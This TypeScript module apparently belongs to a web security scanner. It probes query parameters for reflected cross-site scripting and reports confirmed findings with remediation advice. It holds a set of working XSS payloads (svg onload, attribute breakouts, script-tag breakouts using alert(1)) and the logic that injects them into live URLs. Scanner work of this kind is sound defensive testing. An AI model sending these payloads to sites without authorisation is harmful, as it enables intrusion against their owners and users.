import { randomBytes } from 'node:crypto';
import type { ActiveFinding, ActiveProbe, ActiveResponse } from '../types.js';
import {
  createFinding,
  getParameterTargets,
  probeRequest,
  requestEvidence,
  responseEvidence,
  withQueryValue,
} from '../probe.js';

type XssContext = 'HTML body' | 'HTML attribute' | 'script';
type DelimiterContext =
  | 'html-body'
  | 'attr-double'
  | 'attr-single'
  | 'attr-unquoted'
  | 'script-single'
  | 'script-double'
  | 'script-raw';

interface XssPayload {
  context: XssContext;
  expectedDelimiters: DelimiterContext[];
  technique: string;
  value: string;
}

function isHtmlResponse(response: ActiveResponse): boolean {
  const contentType = response.headers['content-type'] ?? '';
  return /\b(?:text\/html|application\/xhtml\+xml)\b/i.test(contentType);
}

function delimiterContextAt(body: string, targetIndex: number): DelimiterContext | null {
  if (targetIndex < 0 || targetIndex > body.length) return null;

  type LexerMode =
    | 'html-body'
    | 'html-comment'
    | 'tag-open'
    | 'tag-space'
    | 'attr-name'
    | 'attr-after-name'
    | 'attr-before-value'
    | 'attr-double'
    | 'attr-single'
    | 'attr-unquoted'
    | 'script-raw'
    | 'script-single'
    | 'script-double'
    | 'script-template'
    | 'script-line-comment'
    | 'script-block-comment';

  let mode: LexerMode = 'html-body';
  let currentTag = '';
  let isClosingTag = false;
  let selfClosing = false;
  let scriptEscaped = false;

  const closeTagMode = (): LexerMode => (
    !isClosingTag && !selfClosing && currentTag === 'script' ? 'script-raw' : 'html-body'
  );

  for (let i = 0; i < targetIndex; i += 1) {
    const ch = body[i] ?? '';
    switch (mode) {
      case 'html-body': {
        if (body.startsWith('<!--', i)) {
          mode = 'html-comment';
          i += 3;
        } else if (ch === '<') {
          if (body[i + 1] === '/' && /[a-zA-Z]/.test(body[i + 2] ?? '')) {
            isClosingTag = true;
            selfClosing = false;
            currentTag = '';
            mode = 'tag-open';
            i += 1;
          } else if (/[a-zA-Z]/.test(body[i + 1] ?? '')) {
            isClosingTag = false;
            selfClosing = false;
            currentTag = '';
            mode = 'tag-open';
          }
        }
        break;
      }
      case 'html-comment': {
        if (body.startsWith('-->', i)) {
          mode = 'html-body';
          i += 2;
        }
        break;
      }
      case 'tag-open': {
        if (/[a-zA-Z0-9:-]/.test(ch)) {
          currentTag += ch.toLowerCase();
        } else if (/\s/.test(ch)) {
          mode = 'tag-space';
        } else if (ch === '/') {
          selfClosing = true;
          mode = 'tag-space';
        } else if (ch === '>') {
          mode = closeTagMode();
        }
        break;
      }
      case 'tag-space': {
        if (/\s/.test(ch)) {
          break;
        } else if (ch === '/') {
          selfClosing = true;
        } else if (ch === '>') {
          mode = closeTagMode();
        } else {
          selfClosing = false;
          mode = 'attr-name';
        }
        break;
      }
      case 'attr-name': {
        if (ch === '=') {
          mode = 'attr-before-value';
        } else if (/\s/.test(ch)) {
          mode = 'attr-after-name';
        } else if (ch === '>') {
          mode = closeTagMode();
        }
        break;
      }
      case 'attr-after-name': {
        if (/\s/.test(ch)) {
          break;
        } else if (ch === '=') {
          mode = 'attr-before-value';
        } else if (ch === '>') {
          mode = closeTagMode();
        } else if (ch === '/') {
          selfClosing = true;
          mode = 'tag-space';
        } else {
          selfClosing = false;
          mode = 'attr-name';
        }
        break;
      }
      case 'attr-before-value': {
        if (/\s/.test(ch)) {
          break;
        } else if (ch === '"') {
          mode = 'attr-double';
        } else if (ch === "'") {
          mode = 'attr-single';
        } else if (ch === '>') {
          mode = closeTagMode();
        } else {
          mode = 'attr-unquoted';
        }
        break;
      }
      case 'attr-double': {
        if (ch === '"') mode = 'tag-space';
        break;
      }
      case 'attr-single': {
        if (ch === "'") mode = 'tag-space';
        break;
      }
      case 'attr-unquoted': {
        if (/\s/.test(ch)) mode = 'tag-space';
        else if (ch === '>') mode = closeTagMode();
        break;
      }
      case 'script-raw':
      case 'script-single':
      case 'script-double':
      case 'script-template':
      case 'script-line-comment':
      case 'script-block-comment': {
        if (
          ch === '<'
          && body.slice(i, i + 8).toLowerCase() === '</script'
          && /[\s/>]/.test(body[i + 8] ?? '')
        ) {
          isClosingTag = true;
          selfClosing = false;
          currentTag = 'script';
          mode = 'tag-open';
          i += 1;
          break;
        }
        if (mode === 'script-raw') {
          if (body.startsWith('//', i)) {
            mode = 'script-line-comment';
            i += 1;
          } else if (body.startsWith('/*', i)) {
            mode = 'script-block-comment';
            i += 1;
          } else if (ch === "'") {
            mode = 'script-single';
            scriptEscaped = false;
          } else if (ch === '"') {
            mode = 'script-double';
            scriptEscaped = false;
          } else if (ch === '`') {
            mode = 'script-template';
            scriptEscaped = false;
          }
        } else if (mode === 'script-single') {
          if (scriptEscaped) scriptEscaped = false;
          else if (ch === '\\') scriptEscaped = true;
          else if (ch === "'" || ch === '\n' || ch === '\r') mode = 'script-raw';
        } else if (mode === 'script-double') {
          if (scriptEscaped) scriptEscaped = false;
          else if (ch === '\\') scriptEscaped = true;
          else if (ch === '"' || ch === '\n' || ch === '\r') mode = 'script-raw';
        } else if (mode === 'script-template') {
          if (scriptEscaped) scriptEscaped = false;
          else if (ch === '\\') scriptEscaped = true;
          else if (ch === '`') mode = 'script-raw';
        } else if (mode === 'script-line-comment') {
          if (ch === '\n' || ch === '\r') mode = 'script-raw';
        } else if (mode === 'script-block-comment') {
          if (body.startsWith('*/', i)) {
            mode = 'script-raw';
            i += 1;
          }
        }
        break;
      }
    }
  }

  switch (mode) {
    case 'html-body':
      return 'html-body';
    case 'attr-double':
      return 'attr-double';
    case 'attr-single':
      return 'attr-single';
    case 'attr-unquoted':
      return 'attr-unquoted';
    case 'attr-before-value': {
      const nextChar = body[targetIndex] ?? '';
      return nextChar && nextChar !== '"' && nextChar !== "'" && nextChar !== '>' && !/\s/.test(nextChar)
        ? 'attr-unquoted'
        : null;
    }
    case 'script-single':
      return scriptEscaped ? null : 'script-single';
    case 'script-double':
      return scriptEscaped ? null : 'script-double';
    case 'script-template':
      return scriptEscaped ? null : 'script-raw';
    case 'script-raw':
    case 'script-line-comment':
    case 'script-block-comment':
      return 'script-raw';
    default:
      return null;
  }
}

function reflectedDelimiters(body: string, reflection: string, allowed?: DelimiterContext[]): DelimiterContext[] {
  const contexts = new Set<DelimiterContext>();
  let offset = 0;
  while (offset <= body.length - reflection.length && contexts.size < 8) {
    const index = body.indexOf(reflection, offset);
    if (index === -1) break;
    const delimiter = delimiterContextAt(body, index);
    if (delimiter && (!allowed || allowed.includes(delimiter))) contexts.add(delimiter);
    offset = index + Math.max(1, reflection.length);
  }
  return [...contexts];
}

function payloadsFor(delimiter: DelimiterContext, canary: string, aggressive: boolean): XssPayload[] {
  if (delimiter === 'html-body') {
    const payloads: XssPayload[] = [{
      context: 'HTML body',
      expectedDelimiters: ['html-body'],
      technique: 'HTML element injection',
      value: `${canary}</textarea></title><svg/onload=alert(1)>`,
    }];
    if (aggressive) {
      payloads.push({
        context: 'HTML body',
        expectedDelimiters: ['html-body'],
        technique: 'event-handler element injection',
        value: `${canary}<img src=x onerror=alert(1)>`,
      });
    }
    return payloads;
  }

  if (delimiter === 'attr-double') {
    const payloads: XssPayload[] = [{
      context: 'HTML attribute',
      expectedDelimiters: ['attr-double'],
      technique: 'double-quoted attribute breakout',
      value: `"${canary}" autofocus onfocus=alert(1) x="`,
    }];
    if (aggressive) {
      payloads.push({
        context: 'HTML attribute',
        expectedDelimiters: ['attr-double'],
        technique: 'double-quoted tag breakout',
        value: `">${canary}<svg/onload=alert(1)>`,
      });
    }
    return payloads;
  }

  if (delimiter === 'attr-single') {
    const payloads: XssPayload[] = [{
      context: 'HTML attribute',
      expectedDelimiters: ['attr-single'],
      technique: 'single-quoted attribute breakout',
      value: `'${canary}' autofocus onfocus=alert(1) x='`,
    }];
    if (aggressive) {
      payloads.push({
        context: 'HTML attribute',
        expectedDelimiters: ['attr-single'],
        technique: 'single-quoted tag breakout',
        value: `'>${canary}<svg/onload=alert(1)>`,
      });
    }
    return payloads;
  }

  if (delimiter === 'attr-unquoted') {
    const payloads: XssPayload[] = [{
      context: 'HTML attribute',
      expectedDelimiters: ['attr-unquoted'],
      technique: 'unquoted attribute breakout',
      value: `${canary} autofocus onfocus=alert(1) x=`,
    }];
    if (aggressive) {
      payloads.push({
        context: 'HTML attribute',
        expectedDelimiters: ['attr-unquoted'],
        technique: 'unquoted tag breakout',
        value: `>${canary}<svg/onload=alert(1)>`,
      });
    }
    return payloads;
  }

  if (delimiter === 'script-single') {
    const payloads: XssPayload[] = [{
      context: 'script',
      expectedDelimiters: ['script-single'],
      technique: 'single-quoted JavaScript string breakout',
      value: `';alert(1);//${canary}`,
    }];
    if (aggressive) {
      payloads.push({
        context: 'script',
        expectedDelimiters: ['script-single', 'script-double', 'script-raw'],
        technique: 'script element breakout',
        value: `</script><script>alert(1)/*${canary}*/</script>`,
      });
    }
    return payloads;
  }

  if (delimiter === 'script-double') {
    const payloads: XssPayload[] = [{
      context: 'script',
      expectedDelimiters: ['script-double'],
      technique: 'double-quoted JavaScript string breakout',
      value: `";alert(1);//${canary}`,
    }];
    if (aggressive) {
      payloads.push({
        context: 'script',
        expectedDelimiters: ['script-single', 'script-double', 'script-raw'],
        technique: 'script element breakout',
        value: `</script><script>alert(1)/*${canary}*/</script>`,
      });
    }
    return payloads;
  }

  return [{
    context: 'script',
    expectedDelimiters: ['script-single', 'script-double', 'script-raw'],
    technique: 'script element breakout',
    value: `</script><script>alert(1)/*${canary}*/</script>`,
  }];
}

function excerpt(body: string, reflection: string): string {
  const index = body.indexOf(reflection);
  if (index === -1) return body.slice(0, 350);
  return body.slice(Math.max(0, index - 100), Math.min(body.length, index + reflection.length + 100));
}

function xssFinding(
  targetUrl: string,
  requestUrl: string,
  parameter: string,
  response: ActiveResponse,
  payload: XssPayload,
): ActiveFinding {
  return createFinding({
    probe: 'reflected-xss',
    severity: 'high',
    confidence: 'high',
    title: `Reflected XSS in ${payload.context.toLowerCase()} parameter "${parameter}"`,
    description: `The ${parameter} parameter is reflected without output encoding in ${payload.context === 'script' ? 'a' : 'an'} ${payload.context} context. The ${payload.technique} payload was returned verbatim, allowing attacker-controlled markup or script to be interpreted by the browser.`,
    url: targetUrl,
    method: 'GET',
    requestEvidence: requestEvidence('GET', requestUrl, `parameter=${parameter} context=${payload.context} technique=${payload.technique}`),
    responseEvidence: responseEvidence(response, excerpt(response.body, payload.value)),
    remediation: 'Apply context-sensitive output encoding for HTML text, attributes, and JavaScript at every reflection point. Prefer safe DOM APIs and templating auto-escaping, avoid inserting untrusted data into executable contexts, validate expected input formats, and deploy a restrictive Content Security Policy as defense in depth.',
    cwe: 'CWE-79',
    owasp: 'A03:2021-Injection',
  }, `parameter:${parameter}|context:${payload.context}|technique:${payload.technique}`);
}

export const reflectedXssProbe: ActiveProbe = {
  name: 'reflected-xss',
  async run(context) {
    const findings: ActiveFinding[] = [];
    const aggressive = context.options.intensity === 'aggressive';

    for (const target of getParameterTargets(context)) {
      const canary = `ssx${randomBytes(8).toString('hex')}`;
      const canaryUrl = withQueryValue(target.url, target.parameter, canary);
      const canaryResponse = await probeRequest(context, canaryUrl, { followRedirects: false });
      context.report('reflected-xss');
      if (!canaryResponse || !isHtmlResponse(canaryResponse)) continue;

      const delimiters = reflectedDelimiters(canaryResponse.body, canary);
      if (delimiters.length === 0) continue;
      const confirmed = new Set<XssContext>();

      for (const delimiter of delimiters) {
        for (const payload of payloadsFor(delimiter, canary, aggressive)) {
          if (confirmed.has(payload.context)) continue;
          const requestUrl = withQueryValue(target.url, target.parameter, payload.value);
          const response = await probeRequest(context, requestUrl, { followRedirects: false });
          context.report('reflected-xss');
          if (!response || !isHtmlResponse(response)) continue;

          // Alphanumeric canaries survive encoders; requiring the complete context-breaking
          // sequence verbatim in the matching delimiter context distinguishes executable
          // reflection from encoded or trapped output.
          if (!response.body.includes(payload.value)) continue;
          const actualDelimiters = reflectedDelimiters(response.body, payload.value, payload.expectedDelimiters);
          if (actualDelimiters.length === 0) continue;

          findings.push(xssFinding(target.url, requestUrl, target.parameter, response, payload));
          confirmed.add(payload.context);
        }
      }
    }

    return findings.sort((left, right) => left.id.localeCompare(right.id));
  },
};
